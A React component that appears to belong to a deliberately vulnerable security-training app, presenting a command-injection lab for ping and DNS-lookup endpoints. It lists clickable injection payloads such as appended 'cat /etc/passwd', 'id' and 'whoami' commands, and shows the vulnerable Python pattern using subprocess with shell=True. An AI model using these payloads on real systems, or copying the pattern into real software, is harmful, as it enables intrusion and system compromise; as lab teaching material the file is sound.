import { useState } from "react";
import { API, Card, Input, Btn, Output, PayloadChip, VulnBadge } from "./ui";

const PING_PAYLOADS = [
  "127.0.0.1; whoami",
  "127.0.0.1 && id",
  "127.0.0.1; cat /etc/passwd",
  "127.0.0.1; ls -la /",
  "127.0.0.1; cat /etc/hostname",
  "127.0.0.1 | uname -a",
  "; echo 'INJECTED'",
];

const DNS_PAYLOADS = [
  "google.com; id",
  "google.com && whoami",
  "google.com; cat /etc/os-release",
  "; ls /tmp",
];

export default function CommandInjection() {
  const [host,    setHost]    = useState("127.0.0.1");
  const [domain,  setDomain]  = useState("google.com");
  const [pingRes, setPingRes] = useState<any>(null);
  const [dnsRes,  setDnsRes]  = useState<any>(null);
  const [pingErr, setPingErr] = useState("");
  const [dnsErr,  setDnsErr]  = useState("");
  const [pLoad,   setPLoad]   = useState(false);
  const [dLoad,   setDLoad]   = useState(false);

  async function runPing() {
    setPLoad(true); setPingErr(""); setPingRes(null);
    try {
      const res  = await fetch(`${API}/ping`, { method:"POST", headers:{"Content-Type":"application/json"}, body: JSON.stringify({ host }) });
      const data = await res.json();
      setPingRes(data);
    } catch (e: any) { setPingErr(e.message); }
    finally { setPLoad(false); }
  }

  async function runDns() {
    setDLoad(true); setDnsErr(""); setDnsRes(null);
    try {
      const res  = await fetch(`${API}/dns-lookup`, { method:"POST", headers:{"Content-Type":"application/json"}, body: JSON.stringify({ domain }) });
      const data = await res.json();
      setDnsRes(data);
    } catch (e: any) { setDnsErr(e.message); }
    finally { setDLoad(false); }
  }

  return (
    <div>
      <div style={{ marginBottom:"1.5rem" }}>
        <h2 style={{ color:"#fbbf24", margin:0, fontSize:"1.1rem", fontWeight:800 }}>
          Command Injection <VulnBadge type="cmdi" />
        </h2>
        <p style={{ color:"#64748b", fontSize:"0.78rem", marginTop:6 }}>
          The ping and DNS lookup endpoints pass user input directly to <code style={{color:"#fbbf24"}}>subprocess.check_output(cmd, shell=True)</code> — allowing OS command execution.
        </p>
      </div>

      {/* Ping */}
      <Card title="📡 Ping — /api/ping" color="#fbbf24" hint="POST">
        <div style={{ marginBottom:"0.75rem" }}>
          <div style={{ fontSize:"0.62rem", color:"#64748b", marginBottom:6 }}>Quick payloads:</div>
          {PING_PAYLOADS.map(p => <PayloadChip key={p} label={p} onClick={() => setHost(p)} />)}
        </div>
        <Input label="Host" value={host} onChange={setHost} placeholder="127.0.0.1" mono />
        <div style={{ fontSize:"0.65rem", color:"#475569", fontFamily:"monospace", marginBottom:10 }}>
          Executed as: <span style={{ color:"#fbbf24" }}>ping -c 2 <span style={{color:"#f87171"}}>{host}</span></span>
        </div>
        <Btn onClick={runPing} color="#d97706" disabled={pLoad}>{pLoad ? "Running…" : "Send Ping"}</Btn>
        <Output data={pingRes?.output} error={pingErr} />
      </Card>

      {/* DNS */}
      <Card title="🌐 DNS Lookup — /api/dns-lookup" color="#fb923c" hint="POST">
        <div style={{ marginBottom:"0.75rem" }}>
          <div style={{ fontSize:"0.62rem", color:"#64748b", marginBottom:6 }}>Quick payloads:</div>
          {DNS_PAYLOADS.map(p => <PayloadChip key={p} label={p} onClick={() => setDomain(p)} />)}
        </div>
        <Input label="Domain" value={domain} onChange={setDomain} placeholder="google.com" mono />
        <div style={{ fontSize:"0.65rem", color:"#475569", fontFamily:"monospace", marginBottom:10 }}>
          Executed as: <span style={{ color:"#fbbf24" }}>nslookup <span style={{color:"#f87171"}}>{domain}</span></span>
        </div>
        <Btn onClick={runDns} color="#ea580c" disabled={dLoad}>{dLoad ? "Running…" : "Lookup"}</Btn>
        <Output data={dnsRes?.output} error={dnsErr} />
      </Card>

      <Card title="📖 How it works" color="#475569">
        <pre style={{ background:"rgba(0,0,0,0.4)", border:"1px solid rgba(251,191,36,0.2)", borderRadius:6, padding:"10px 14px", color:"#fbbf24", fontSize:"0.72rem", margin:0 }}>
{`host = data.get("host", "127.0.0.1")
cmd  = f"ping -c 2 {host}"          # ← user input injected
result = subprocess.check_output(
    cmd, shell=True               # ← shell=True is the vulnerability
)`}
        </pre>
      </Card>
    </div>
  );
}
